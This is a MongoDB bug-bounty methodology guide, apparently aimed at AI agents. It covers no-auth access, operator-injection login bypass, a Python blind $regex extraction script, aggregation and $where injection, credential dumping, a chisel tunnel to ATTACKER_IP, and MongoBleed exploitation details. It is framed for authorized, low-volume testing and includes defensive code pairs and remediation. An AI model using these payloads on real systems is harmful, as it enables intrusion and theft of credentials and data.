---
technology: "MongoDB"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: "1.2"
last-refresh: "2026-12-15"
source: "corpus-mined (11 writeups, pass 1 2026-11-12) + upstream-verified (MongoDB docs: security checklist, IP binding, server-side JavaScript / --noscripting; MongoBleed CVE-2025-14847 and 2026 Server advisories); supplement 1 2026-12-15: Mongoose CVE-2024-53900 version gate, Content-Type switching, unknown-operator fingerprint, NoSQLMap/nosqli tools, zlib-off knob, parser-disagreement cross-ref — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "corpus-mined 11-writeup basis (above). Wave 4 HT enrichment 2026-11-13: Phases 6-7 (MongoBleed CVE-2025-14847 pre-auth zlib heap disclosure — verified against MongoDB's December 2025 security-update post and the Unit 42 threat brief; ObjectId prediction as an IDOR lever — tool age and client-side-generation caveats carried) + Shodan/brute folds in the tool map, rewritten from HackTricks (src/network-services-pentesting/27017-27018-mongodb.md), CC BY-NC 4.0, accessed 2026-11-13. FastAPI-standard enrichment 2026-12-02: added the where-the-money triage table, VULNERABLE/SECURE code pairs for operator and $where injection, an aggregation-pipeline injection phase ($lookup cross-collection read, $merge/$out write, blind $where oracle), scope/noise discipline, a verified CVE quick table (current-year advisories), a coverage-closeout section, and a References verification trail. Sources consulted: MongoDB security checklist/hardening docs (v8.0); OWASP WSTG NoSQL-injection testing; Rapid7/Unit 42/Akamai/Horizon3/Wiz/Qualys MongoBleed CVE-2025-14847 writeups (fixed-version set 4.4.30/5.0.32/6.0.27/7.0.28/8.0.17/8.2.3, CVSSv4 8.7, CISA KEV 2025-12-29 confirmed; the prior 3.6-through-8.2 range left intact as it matches the per-branch fix set); NVD/CSA/Debian for CVE-2026-82067 (case-sensitivity auth-disable), CVE-2026-6914 (MD5/BSON DoS), CVE-2026-25611 (unauth memory-exhaustion DoS); Intigriti/Invicti/Soroush aggregation-injection notes. No prior claim required correction. SUPPLEMENT 1 2026-12-15: six verified deltas from aw-junaid/bug-bounty NoSQL-injection methodology+cheatsheet — GHSA-m7xq-9374-9rvx / CVE-2024-53900 (Mongoose $where search-injection, fixed 8.8.3/7.8.3/6.13.5/5.13.23; impact bounded to the mongod JS sandbox, the source RCE framing corrected), Content-Type switching, unknown-operator error fingerprint, NoSQLMap + nosqli tool mapping, net.compression.compressors zlib-off knob (verified against the MongoDB configuration-file docs), CVE-2017-12635 cross-referenced to the couchdb unit. Refused: sleep() $where payload (sandbox exposes no sleep), couch-auth CVE-2024-57177 and Couchbase/N1QL material (off-unit), exposure statistics, legacy HTTP status interface, Agartha Burp extension and ModSecurity WAF rule (unverified)."
---

# MongoDB bug-bounty methodology

Companion overview: [[mongodb]].

**Audience:** bug-bounty hunters and red teamers under written authorization. Everything here assumes you respect the program's rules of engagement and avoid destructive or high-volume tests (connection floods, MongoBleed heap-scraping at scale, `$where` busy-loops in parallel) unless they are explicitly permitted and monitored. Every technique below is single-request or low-volume and evidence-oriented; state-changing actions (`$merge`/`$out`, write-back, deletes) are gated and called out where they appear.

The two canonical deployment sins drive almost every payout: **access control is off until someone turns it on**, and **the query language is the injection surface** — an application that merges a request object into a query lets the caller supply *operators*, not just values. Work the phases in order on a fresh target; Phases 1–3 are where the money is.

## Where the money is (triage priority)

| Priority | Class | Typical MongoDB shape | Severity |
|---|---|---|---|
| 1 | No-auth walk-in | Exposed 27017 with access control never enabled — `mongosh` connects, `show dbs` lists everything | Critical |
| 2 | Operator injection → auth bypass | `password[$ne]=x` / `{"password":{"$ne":null}}` reaches the query builder | High–Critical |
| 3 | Blind extraction via `$regex` | Auth-check oracle + `$regex` anchor walks a secret character by character | High |
| 4 | Aggregation-pipeline injection | User JSON reaches `aggregate()` → `$lookup` reads other collections, `$merge`/`$out` write | High–Critical |
| 5 | `$where` / server-side JavaScript | User string concatenated into a `$where` predicate — blind oracle, DoS, data manipulation | High |
| 6 | Credential / URI exposure | `.env`, `connect_db.js`, `dbURI` constants hand you the connection string | High |
| 7 | ObjectId-as-authorization IDOR | `_id` is the only ownership check; neighbours are predictable within a generator/time window | Medium–High |
| 8 | MongoBleed pre-auth heap disclosure | CVE-2025-14847 — unauth memory leak when zlib compression is negotiable (version-gated) | High |
| 9 | Auth-subsystem disabled by misconfig | CVE-2026-82067 — case-sensitivity bug leaves authorization off at startup (version-gated) | Critical |
| 10 | Unauthenticated DoS | CVE-2026-25611 / CVE-2026-6914 — crafted messages crash or exhaust the server | Medium |

Phase 0 builds the target map; Phases 1–5 are the payout core; Phases 6–7 round out coverage. The single most productive sentence: **authentication defaults off, and even when it is on, an operator-typed HTTP parameter is still a query fragment.**

## Phase 0 — Recon

**Precondition:** network reach to a candidate port, or a foothold host from which an internal `mongod` is reachable.

```
27017/tcp open  mongodb
nmap -sV --script "mongodb-*" -p 27017 198.51.100.x   # version + db enumeration NSE
```
Expected output — the `mongodb-info` script returns a build-info block (version, `gitVersion`, OpenSSL, allocator, `maxBsonObjectSize`), and on an auth-off server `mongodb-databases` lists every database. No version in banner? The handshake still leaks build info to NSE. Port semantics: **27017** is any `mongod`/`mongos` listener, **27018** the shard-member default (`--shardsvr`), **27019** the config-server default (`--configsvr`). Find mongod bound inside container networks via `ss -lntp` on a foothold host (`127.0.0.1:27017`, `172.17.0.x:27017` (the container bridge address `ss` reported)) — then tunnel (Phase 4).

**Decision point:** `mongodb-databases` returns databases → walk-in (Phase 1), full compromise path. Script reports auth required → the daemon has `--auth`; pivot to app-layer injection (Phases 2–5) and URI hunting (Phase 4). Version line present → match it against the CVE table (Phase 6) before anything else, because a version-gated pre-auth bug (MongoBleed, auth-disable) short-circuits the rest.

**Evidence to capture:** the full `-sV`/NSE output (version + database list), and the exact `ss`/`nmap` line showing the bound address. Record the version string verbatim — it is your CVE-match baseline and the thing a triager will check first.

## Phase 1 — The walk-in (no-auth access)

Try connection before anything clever — auth is off until deliberately enabled (the security checklist's first item is "enable access control"):

```bash
mongosh mongodb://198.51.100.x:27017          # legacy shells: mongo <host>/<port>
mongosh mongodb://127.0.0.1:8181              # via tunnel
> show dbs
> use <appdb>
> show collections
> db.users.find()
```
Expected output — on an open server, `show dbs` prints `admin`, `config`, `local`, and every application database with sizes; no password is ever prompted. An `Authentication failed`/`command requires authentication` error means access control is on.

Decision: any DB listing = full compromise path; dump `users` collections for password hashes/tokens and the `admin`/`local` databases. If `show dbs` errors with auth required → Phase 2/3 still apply through the app, and Phase 4 for URI creds.

**The misconfig that re-opens a "secured" server (CVE-2026-82067, version-gated):** a case-sensitivity bug in configuration validation can leave the authorization subsystem **disabled at startup even when `authorization: enabled` is set** — an unauthenticated network attacker then performs arbitrary administrative operations. If `nmap` reported a server-side auth requirement but the version is 7.0.x < 7.0.41 / 8.0.x < 8.0.30 / 8.3.x < 8.3.9, re-try the bare `mongosh` connection and `db.adminCommand({connectionStatus:1})`: `authInfo.authenticatedUsers: []` plus the ability to run `listDatabases` is the proof. Confirm the config *intended* auth before claiming it — this is a "secured config, open server" finding, not a plain walk-in.

**Evidence to capture:** the `mongosh` session transcript showing a successful connect with no credentials, `show dbs` output, and one non-sensitive document from an app collection as proof of read. Do **not** dump full collections — one representative record is the PoC; bulk exfil is both out of scope and loud.

## Phase 2 — NoSQL operator injection (auth bypass)

The application merges user input into a query object. Test both encodings on every login/search/reset endpoint:

**Form-encoded (Express `body-parser` extended):**
```
user=admin&password[$ne]=admin
username[$ne]=toto&password[$ne]=toto
username[$regex]=.*&password[$regex]=.*
```
**JSON body / API:**
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": undefined}, "password": {"$gt": undefined}}
{"email":"attacker@example.com","code":{"$ne": null}}      // reset-code bypass
q[$ne]=test&limit=2                                          // REST query params
```
Vulnerable servers evaluate the operator object server-side (`db.users.find({user:"admin", pass:{$ne:"admin"}})` matches the real admin row). Oracle: response differs (redirect to `/home.php`, session cookie, different error) vs a wrong-password control request. `$gt:0`/`$ne:null` on secondary fields (codes, IDs) bypasses non-login checks too.

Detection ladder: inject `$ne` → if server 500s or behavior changes, the input reaches the query builder → try `$regex` (Phase 3) → escalate to `$where` (JavaScript, Phase 5) only as a last resort.

### Code pairs — where the bug lives

```js
// VULNERABLE — the request object is merged straight into the query.
// password = {"$ne": null} matches the admin row without the password.
app.post('/login', async (req, res) => {
  const user = await User.findOne({
    username: req.body.username,
    password: req.body.password,
  });
  if (user) req.session.uid = user._id;         // authenticated as whoever matched
});

// SECURE — reject object-typed credentials, compare a hash, never let an
// operator reach the query builder.
app.post('/login', async (req, res) => {
  const { username, password } = req.body;
  if (typeof username !== 'string' || typeof password !== 'string')
    return res.sendStatus(400);                  // {$ne:...} is an object -> 400
  const user = await User.findOne({ username });
  if (user && await bcrypt.compare(password, user.passwordHash))
    req.session.uid = user._id;
});
```

The defensive controls to recognise in source: a type guard (`typeof x !== 'string'`), `mongo-sanitize`/`express-mongo-sanitize` stripping keys that start with `$` or contain `.`, or a mongoose schema that casts the field to `String` (mongoose casts scalar paths, so `{$ne:null}` on a `String`-typed field is often rejected — but a `Mixed`/`Object` field, or a raw-driver call, is not). A 400/422 on the operator payload and an identical "wrong password" response for `$ne` and a literal wrong value is the secure behaviour.

**Evidence to capture:** the control request (literal wrong password → 401/"invalid") and the injection request (`password[$ne]=x` → 302/session cookie) side by side, with the single differing response line highlighted. One successful bypass request is the PoC; do not iterate login attempts at volume.

## Phase 3 — Blind extraction with `$regex`

When a bypass works but data isn't returned, use the auth-check oracle to pull field values character by character (classic NoSQL equivalent of `SUBSTRING`):

```python
import requests, string
known = ""
while True:
    for c in string.printable:
        r = requests.post("http://example.com/login", data={
            "username[$regex]": f"^{known}{c}",
            "password[$ne]": "x",
        }, allow_redirects=False)
        if r.status_code == 302:          # success oracle
            known += c; break
    else:
        break
print(known)                              # e.g. admin password
```
Anchoring note: `^` anchors the prefix; escape regex metacharacters in `known` (`.`, `*`, `+`, `?`, `(`, `[`, `\`) or a value containing them derails the walk. Same shape works against JSON APIs (`{"username":{"$regex":"^a"}}`) and cookie/session blobs (`"password":"abcd"` with a `startsWith`-style clause — brute each character of a stored hash). For case-sensitive values add the `i`-less form first, then confirm case.

**Oracle hygiene:** before trusting the oracle, fix a known-true control (`username[$regex]=^` matches everything → success) and a known-false control (`username[$regex]=^zzz-nonexistent` → failure). If the two do not differ, the endpoint is not a clean oracle and you are chasing noise. Timing can be the oracle when status/body do not differ, but treat timing results as weaker and repeat before reporting.

**Evidence to capture:** the control pair (true/false) proving the oracle, plus the extracted value and the request that confirmed its final character. Extract only as much of a secret as proves the vulnerability — the first 6–8 characters of a hash or password, not the whole value. Keep the request count low and serial; a few hundred single requests is a demonstration, tens of thousands is abuse.

## Phase 4 — Credential and URI hunting (host/app side)

Connection URIs are the credentials; grep for them once you have file read:

```
.env:                 URL_DATABASE="mongodb://localhost:27017"     (often no user:pass)
app source:           mongoose.connect('mongodb://localhost/blog')
config:               const dbURI = "mongodb://dev:***@localhost/dev?..."
connect_db.js:        dbName option names the application database
```
Credentialed URIs → replay against the daemon (`mongosh "mongodb://user:pass@127.0.0.1:27017/admin?authSource=admin"`). The `authSource` matters: SCRAM users live in the database that created them (usually `admin`); a URI that omits `authSource` against the wrong default DB fails with "Authentication failed" even with correct creds — try `?authSource=admin` before concluding the creds are dead. Containerized instances: port-forward with chisel from the foothold (`chisel client ATTACKER_IP:8000 R:8181:172.17.0.x:27017` (the container bridge address `ss` reported)), then `mongosh mongodb://localhost:8181`.

**Evidence to capture:** the file path and the URI with the password redacted in the report (`mongodb://dev:***@...`), plus a single authenticated `db.runCommand({connectionStatus:1})` showing the authenticated user — proof of valid creds without dumping data. Note where the URI was found; a credential in a client-readable `.env` served over HTTP is itself the finding, separate from any DB access it grants.

## Phase 5 — Aggregation-pipeline and server-side JavaScript injection

When user input reaches `aggregate()` (an array of stages) rather than `find()`, the blast radius widens: a single injected stage can read *other* collections or write back. Tells that an aggregation is in use: the parameter is (or can be) a JSON **array**, or the app accepts `$match`/`$group`/`$sort` keys from the client.

### 5.1 `$lookup` — cross-collection read (find() can't do this)

A `find()` injection is confined to the queried collection. `$lookup` joins another collection into the result, so an injected pipeline reads data the endpoint was never meant to expose:

```json
[
  {"$match": {"public": true}},
  {"$lookup": {"from": "users", "localField": "x", "foreignField": "x", "as": "leak"}},
  {"$project": {"leak.passwordHash": 1, "leak.email": 1}}
]
```
Decision point: if the endpoint reflects any joined field, you have cross-collection read — escalate from "injection" to "arbitrary read of sibling collections". Enumerate collection names first (from `$where` errors, `listCollections` if reachable, or app knowledge).

### 5.2 `$merge` / `$out` — write-back (STATE-CHANGING — gate explicitly)

`$out` replaces a whole collection with the pipeline's output; `$merge` writes/updates documents in a target collection. Both are **destructive** and must not be fired at a live target without explicit written authorization naming write testing. Demonstrate the capability on a scratch collection you created, or describe the reachable sink and stop — a read-only PoC (`$lookup` leak above, or an error that proves `$out` is accepted) is enough to report "pipeline injection reaches write stages". Report it as Critical and recommend the fix at the input boundary (see 5.4).

### 5.3 `$where` / server-side JavaScript — blind oracle and DoS

`$where` runs a JavaScript predicate per document. User input concatenated into it is both an auth/blind oracle and a denial-of-service primitive:

```js
// VULNERABLE — user string concatenated into a $where predicate.
// name = "' || this.isAdmin || '"   flips the match; a busy-loop stalls the worker.
const docs = await db.collection('products').find({
  $where: `this.name == '${req.query.name}'`
}).toArray();

// SECURE — structured query only; disable server-side JS at the daemon.
const docs = await db.collection('products')
  .find({ name: String(req.query.name) }).toArray();
// mongod.conf:  security.javascriptEnabled: false   (or start with --noscripting)
```

Blind boolean oracle: `{"$where": "this.password.length == 8"}` returns rows (or not) based on a true/false predicate — the same character-walk as Phase 3 without `$regex`. Timing is unreliable here: modern server-side JS has no `sleep()` and no network egress (the sandbox exposes neither), so out-of-band exfil is legacy-only and a time-based oracle means a CPU busy-loop — which is really a DoS, so run it **once** to prove the predicate executes, never in a loop. The durable fix is `security.javascriptEnabled: false`; if the target has it set, `$where`, `mapReduce`, and `$accumulator`/`$function` all error, and this whole surface is closed.

**Evidence to capture:** for `$lookup`, the response containing a field from the joined collection. For `$where`, the true-vs-false oracle pair (one predicate that matches, one that doesn't) and the single request proving JS executes. For write stages, the authorization reference and a scratch-collection demonstration — never a live write.

## Phase 6 — Post-access actions

```js
show dbs
use admin; db.system.users.find()          // SCRAM credential documents (crackable)
use <appdb>; show collections
db.users.find().pretty()                   // hashes, tokens, emails
db.getCollectionNames()
```
Hash formats: SCRAM iterations are expensive to crack — prefer token/session reuse and password reuse against SSH/admin panels. Check for `mongod` running as root and writable `dbPath` if you need host impact.

**Evidence to capture:** collection names and a single representative document per sensitive collection (redacted). The report impact is "read/write of every database"; one proof-of-read document plus the `connectionStatus` output demonstrates it without exfiltrating the dataset. Clean up any test documents you created.

## Phase 7 — MongoBleed: pre-auth heap disclosure (CVE-2025-14847)

MongoBleed (disclosed 2025-12-19; CISA KEV-listed 2025-12-29 with a public PoC and a Metasploit scanner module; CVSSv4 **8.7**; upstream-verified against MongoDB's December 2025 security update, the Unit 42 threat brief, and Rapid7/Akamai/Horizon3/Wiz/Qualys analyses) is an unauthenticated memory disclosure in how the server handles zlib-compressed wire messages. It affects the 3.6-through-8.2 release lines when zlib is among the negotiated compressors; the attacker needs only network reach to the listener, nothing else:

- The `OP_COMPRESSED` header carries an attacker-supplied `uncompressedSize`; the decompression logic returns the allocated buffer size rather than the actual decompressed length, so the server copies back more than the payload — the surplus is uninitialized heap data (other connections, WiredTiger cache, `/proc` artifacts).
- Omit the BSON `\x00` terminator from the crafted document and the parser keeps scanning the oversized buffer for one; the resulting error response echoes the message AND the scanned heap bytes — pre-auth.
- Aggregation: repeat with varying lengths/offsets to reassemble secrets (credentials, API keys, session tokens). It is read-only (no RCE) and LOUD — thousands of short-lived connections; expect rate limits and detection, and scope accordingly.

Gate before claiming, in order:
1. Confirm the version line against the fixed set — patched in **4.4.30, 5.0.32, 6.0.27, 7.0.28, 8.0.17, 8.2.3**; 4.2/4.0/3.6 are EOL with no fix, so those are upgrade-only. Atlas was auto-patched; self-hosted needs the December 2025 patch set.
2. Confirm zlib is actually negotiable — `db.adminCommand({getParameter: 1, networkMessageCompressors: 1})` (the attacker advertises zlib in the handshake; the server must offer it too). No zlib in the negotiated compressors → not exploitable regardless of version.

**Evidence to capture:** the version string, the compressor-parameter output proving zlib is offered, and a single crafted response whose error body contains non-echoed bytes (redact anything that looks like real secrets — report that leakage occurred and its shape, not the harvested data). One disclosure request is the PoC; iterating to reassemble live secrets is aggregation you do not need and should not do on someone else's data.

## Phase 8 — ObjectId prediction as an IDOR lever

ObjectIds are 12 bytes shown as 24 hex chars: a 4-byte big-endian Unix timestamp (readable via `ObjectId().getTimestamp()` in mongosh), a per-process random value (5 bytes in the current spec — older layouts used machine identifier + PID), and a 3-byte incrementing counter. IDs from the SAME generator inside a narrow time window therefore differ only in the counter — which is why APIs that use `_id` as the only authorization ("if you know the ObjectId you must own it") are attackable: learn one ID, predict its neighbors, walk them. mongo-objectid-predict generates candidate neighbors from a seed ObjectId (the public repo is 2018-era and models the old machine/PID layout — port or re-verify its assumptions before relying on the output).

Two honesty gates: drivers generate IDs CLIENT-side (different processes carry different random components — prediction fails across them), and generated candidates are probes, not proof a resource exists or is authorized; every candidate still needs the API to actually serve it. Treat this as a two-account BOLA test with predicted IDs: register your own object, read its `_id`, predict neighbours, and confirm the API returns *another user's* object. The finding is the server returning a 200 with a foreign object — the prediction is just how you found the ID.

**Evidence to capture:** your own object's `_id`, the predicted neighbour, and the response showing a foreign object returned to your token. ID enumeration is the weak part of the report; the ownership failure is the finding — frame it that way.

## Hardening flags you'll be fighting (upstream)

- `--auth` / `security.authorization: enabled` — access control (OFF by default; the security checklist's first item is to enable it). Note CVE-2026-82067: a case-sensitivity bug could leave this *set but not applied* on vulnerable builds.
- `net.bindIp` — localhost default since MongoDB 3.6; `--bind_ip_all` widens it.
- `security.javascriptEnabled: false` / `--noscripting` — disables `$where`, `mapReduce`, `$function`, `$accumulator` (closes Phase 5.3). On by default.
- `networkMessageCompressors` — includes `snappy,zstd,zlib` by default on recent builds; zlib being offered is the MongoBleed precondition (Phase 7).
- SCRAM default auth mechanism; app roles should be least-privilege (`readWrite` on one DB, not `root`).

## Scope and noise discipline — what NOT to do at volume

- **No connection floods.** MongoBleed heap-scraping and SCRAM brute (`mongodb-brute`) are both naturally high-volume. One disclosure request and one auth probe prove the capability; thousands of connections are abuse, trip rate limits, and corrupt your own evidence. Never run `mongodb-brute` against a program target without explicit authorization for credential testing.
- **No bulk exfil.** `mongodump`/`mongoexport` pull whole databases — appropriate on your own scratch instance, not on a finding. One representative document per collection is the PoC.
- **`$where` busy-loops and `$out`/`$merge` are destructive or DoS-adjacent.** Fire each once to prove the sink is reachable, then stop; they are gated on explicit written authorization naming DoS/write testing.
- **`$regex` extraction stays serial and short.** Pull enough of a secret to prove the oracle, not the whole value.
- **Internal network from a MongoDB foothold.** Tunnelling to reach a containerized `mongod` is in bounds under the engagement; port-scanning the internal network from it is not unless the rules of engagement say so.

## Verified CVE quick table (weighted to current-year advisories)

| Release(s) | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| Server 3.6–8.2 w/ zlib | CVE-2025-14847 ("MongoBleed") | **Pre-auth** heap memory disclosure: `OP_COMPRESSED` decompression returns buffer size not decompressed length; error responses echo uninitialized heap (creds, tokens). CVSSv4 8.7, CISA KEV, public PoC | 4.4.30 / 5.0.32 / 6.0.27 / 7.0.28 / 8.0.17 / 8.2.3 (4.2/4.0/3.6 EOL) |
| Server 7.0 < 7.0.41, 8.0 < 8.0.30, 8.3 < 8.3.9 | CVE-2026-82067 | Improper case-sensitivity in config validation leaves the **authorization subsystem disabled at startup** even when auth is configured → unauthenticated admin operations (CWE-178) | 7.0.41 / 8.0.30 / 8.3.9 |
| Server 7.0 < 7.0.32, 8.0 < 8.0.21, 8.1/8.2 | CVE-2026-6914 | Integer underflow computing an MD5 checksum over crafted BSON → server crash / loss of availability (CWE-191); requires the app to accept attacker-submitted BSON | 7.0.32 / 8.0.21 (+ 8.1/8.2 patch) |
| Server (various, 2026) | CVE-2026-25611 | A series of crafted **unauthenticated** messages exhausts memory and crashes the server (DoS) — confirm the fixed version against the MongoDB advisory for your branch | per-branch advisory |
| Server (authed) | CVE-2026-25613 | An authorized user querying a collection with a malformed **compound wildcard index** crashes the server (post-auth DoS) | per-branch advisory |

One line of older context, since methods not archaeology are the product: pre-3.6 instances bound `0.0.0.0` by default and seeded the 2017 and Meow/Enigmapass ransomware waves — the walk-in (Phase 1) is the same technique, just now requiring a mis-bind (`--bind_ip_all`) rather than a default. The IBM/Spring-Security CVEs that surface under "MongoDB Enterprise Advanced" are bundled-component bugs, not Server bugs — don't attribute them to the database in a report.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked hard and could not break is evidence; a checklist you ticked is not. For each, record the method, the payloads, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The listener accepts an unauthenticated session | every `mongosh`/driver connect returns an auth-required error, including the CVE-2026-82067 re-try on a vulnerable version |
| An operator-typed parameter reaches the query builder | every `$ne`/`$gt`/`$regex` payload returns the same response as a literal wrong value (400/422 or identical failure) |
| A response difference forms an extraction oracle | true/false `$regex` controls produce identical responses (no oracle) |
| User JSON reaches `aggregate()` with injectable stages | array/`$`-keyed input is rejected or confined; `$lookup`/`$merge`/`$where` never evaluate |
| Server-side JavaScript executes | `$where`/`mapReduce`/`$function` error (`security.javascriptEnabled: false`) |
| `_id` alone authorizes access to an object | every predicted/foreign ObjectId returns 403/404, not the object |
| A connection URI with usable creds is reachable from the app side | no `.env`/config/source path exposes a credentialed or credential-free URI |
| The version is exposed to a pre-auth bug | version is at/above the fixed set, or zlib is not offered (MongoBleed), or the build predates the auth-disable range |

The claim you can rarely close from outside: whether `security.javascriptEnabled` is `false` and whether proxy rate-limits blunt MongoBleed — name these as deployment requirements on the operator, not properties you proved.

## Tool map (named in prose)

mongosh (and legacy `mongo` shell), nmap `mongodb-*` NSE scripts (enumeration; `mongodb-brute` checks whether credentials are enforced — authorization-gated), mongoose-aware request tooling (curl/Burp Repeater for `$ne`/`$regex` payloads), Python requests for regex-extraction scripts, chisel/socat for tunneling, mongodump/mongoexport for bulk exfil **on your own scratch instance only**, the Metasploit `auxiliary/scanner/mongodb/cve_2025_14847_mongobleed` module (MongoBleed detection — single-probe, not a scraper). Shodan surface: `"mongodb server information"` — filter `-"partially enabled"` for fully open servers, keep the bare form to find auth-partial ones. mongo-objectid-predict for `_id`-as-authorization IDOR walks (Phase 8).

## Reporting

1. **Title — impact first.** "Unauthenticated read/write of every database on 27017" or "Login auth bypass via `$ne` operator on `POST /login`" beats "NoSQL injection found".
2. **Preconditions.** Network reach, one or two test accounts, nothing exotic. Name the version where a finding is version-gated.
3. **Steps / PoC.** Copy-pasteable `mongosh`/`curl`/Python, one request per step, control vs injection side by side.
4. **Evidence.** Redacted response bodies or a single proof document; never exfiltrate more than the proof needs; clean up test data.
5. **Remediation.** Point at the exact control: enable `--auth` and least-privilege roles; type-guard/sanitize operator input; allowlist aggregation stages or forbid client-supplied pipelines; `security.javascriptEnabled: false`; patch to the fixed version and disable zlib if unused.

## References

- MongoDB Manual — Security Checklist (enable access control, limit network exposure, disable server-side scripting) — https://www.mongodb.com/docs/manual/administration/security-checklist/
- MongoDB Manual — Security Hardening — https://www.mongodb.com/docs/v8.0/core/security-hardening/
- OWASP WSTG — Testing for NoSQL Injection (`$where` and operator injection) — https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection.html
- NVD — CVE-2025-14847 (MongoBleed) — https://nvd.nist.gov/vuln/detail/CVE-2025-14847
- Rapid7 — MongoBleed CVE-2025-14847 analysis and scanner module — https://www.rapid7.com/blog/post/etr-mongobleed-cve-2025-1484-critical-memory-leak-in-mongodb-allowing-attackers-to-extract-sensitive-data/
- Horizon3 — CVE-2025-14847 memory disclosure (fixed-version set, trigger conditions) — https://horizon3.ai/attack-research/vulnerabilities/cve-2025-14847/
- Akamai — CVE-2025-14847 MongoBleed (CISA KEV 2025-12-29) — https://www.akamai.com/blog/security-research/cve-2025-14847-all-you-need-to-know-about-mongobleed
- Wiz — MongoBleed CVE-2025-14847 exploited in the wild — https://www.wiz.io/blog/mongobleed-cve-2025-14847-exploited-in-the-wild-mongodb
- Unit 42 (Palo Alto Networks) — MongoBleed threat brief — https://unit42.paloaltonetworks.com/?p=170535
- NVD — CVE-2026-82067 (case-sensitivity → authorization disabled at startup) — https://nvd.nist.gov/vuln/detail/CVE-2026-82067
- CSA Singapore — High-Severity Vulnerability in MongoDB Server (CVE-2026-82067) — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2026-122/
- NVD — CVE-2026-6914 (MD5/BSON integer underflow DoS) — https://nvd.nist.gov/vuln/detail/CVE-2026-6914
- Debian security tracker — CVE-2026-6914 (affected/fixed ranges) — https://security-tracker.debian.org/tracker/CVE-2026-6914
- Ubuntu security — CVE-2026-25611 (unauthenticated memory-exhaustion DoS) — https://ubuntu.com/security/CVE-2026-25611
- Debian security tracker — CVE-2026-25613 (compound wildcard index crash) — https://security-tracker.debian.org/tracker/CVE-2026-25613
- Intigriti — Exploiting NoSQL injection (aggregation pipelines, `$lookup`) — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-nosql-injection-nosqli-vulnerabilities
- Soroush Dalili — MongoDB NoSQL Injection with Aggregation Pipelines (`$lookup`/`$merge`) — https://soroush-blog-sveltekit.pages.dev/blog/mongodb-nosql-injection-with-aggregation-pipelines
- Invicti — NoSQL injection cheat sheet (`$where`, blind oracle, JS-sandbox limits) — https://www.invicti.com/blog/web-security/nosql-injection-cheat-sheet

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Diff verdict: the source's core material maps onto existing phases wholesale — operator-injection payloads in both encodings to Phase 2, blind `$regex` extraction (down to its Python loop) to Phase 3, `$where` code pairs and JS-sandbox honesty notes to Phase 5.3, aggregation-pipeline injection to Phase 5, MongoBleed to Phase 7 and the CVE table, and the sanitize/cast/schema defensive recognitions to the Phase 2 controls paragraph. About twenty of its concrete claims were already covered; six deltas survived verification. Advisory check at write time: CVE-2024-53900 is real and is Mongoose's `$where` "search injection" (GHSA-m7xq-9374-9rvx) — though the circulating "Mongoose RCE" framing overstates it (item 1) — while its CouchDB companion CVE-2017-12635 verifies with the claimed duplicate-`roles`-key mechanism but is already owned by [[couchdb]] (item 6). Traps excluded rather than written: the source's `{"$where":"sleep(5000)"}` payload (mongod's JS sandbox exposes no `sleep()` — Phase 5.3 already documents this), and its Couchbase/N1QL and couch-auth CVE-2024-57177 material (CouchDB/Couchbase-family surfaces, off-unit here).

1. **Mongoose version gate — CVE-2024-53900, `$where` search injection (GHSA-m7xq-9374-9rvx).** Mongoose releases before 8.8.3 / 7.8.3 / 6.13.5 / 5.13.23 passed a `$where` clause through their query/filter API paths — the advisory's own framing is "search injection": user-controlled JSON reaching a mongoose filter could carry server-side JavaScript into the query, not just comparison operators. Gate the ODM version the way Phase 7 gates the server version: on an unpatched mongoose line, every user-reachable mongoose filter is a Phase 5.3 surface even when the operator-injection tests (Phase 2) come back clean. Impact honesty: the injected JS runs inside mongod's JS sandbox — data read/manipulation and the Phase 5.3 blind-oracle/DoS primitives, not OS-level RCE (the source's `require('child_process')` payload cannot execute; the sandbox exposes neither `require` nor process APIs). `security.javascriptEnabled: false` closes it regardless of ODM version.

2. **Content-Type switching on injection endpoints.** Phase 2 tests the form and JSON encodings; the switch itself is the move generic scanners miss. Frameworks route body parsing on the `Content-Type` header, so an endpoint built for `application/x-www-form-urlencoded` will usually parse a re-sent request as JSON once you flip the header to `application/json` — and input handling written for the form path (type guards, key stripping) frequently does not cover the JSON path, or the reverse. Run all four combinations on every login/search/reset endpoint: form-encoded literal, form-encoded bracket notation, JSON-body operators, and the switched-header re-send. The inverse also holds: where JSON bodies are filtered, some query-string parsers still coerce `param[$ne]=` bracket notation into objects.

3. **Unknown-operator error as the fingerprint.** When response-diff oracles are flat, probe with a `$`-keyed operator the server cannot know — `{"username": {"$nosuchoperator": 1}}`. A distinct unknown-operator-style Mongo error proves two things at once without attempting any bypass: the input reaches the query builder, and the backend is MongoDB. A 400/422 or a response identical to a literal garbage value means the operator never evaluated — the secure behaviours in the Phase 2 controls paragraph.

4. **Tool-map additions.** NoSQLMap (codingo/NoSQLMap) — a NoSQL-auditing scanner modelled on sqlmap that drives operator-injection and anonymous-access checks against a target endpoint — and nosqli (Charlie-belmer/nosqli), a lightweight single-URL scanner for the same class. Both are online, volume-generating tools: the scope/noise discipline applies unchanged — authorization-gated, low volume, and the report's PoC stays the hand-crafted control/injection pair, never a scanner output.

5. **The zlib-off knob for unpatchable branches.** Phase 7's remediation says "disable zlib"; the concrete form, verified against MongoDB's configuration-file docs: `net.compression.compressors: snappy,zstd` in mongod.conf (default `snappy,zstd,zlib`) and a restart. With zlib off the negotiation table, the MongoBleed precondition is gone even on the EOL 4.2/4.0/3.6 lines that will never receive the patch — recommend it verbatim when upgrading is not on the customer's timeline.

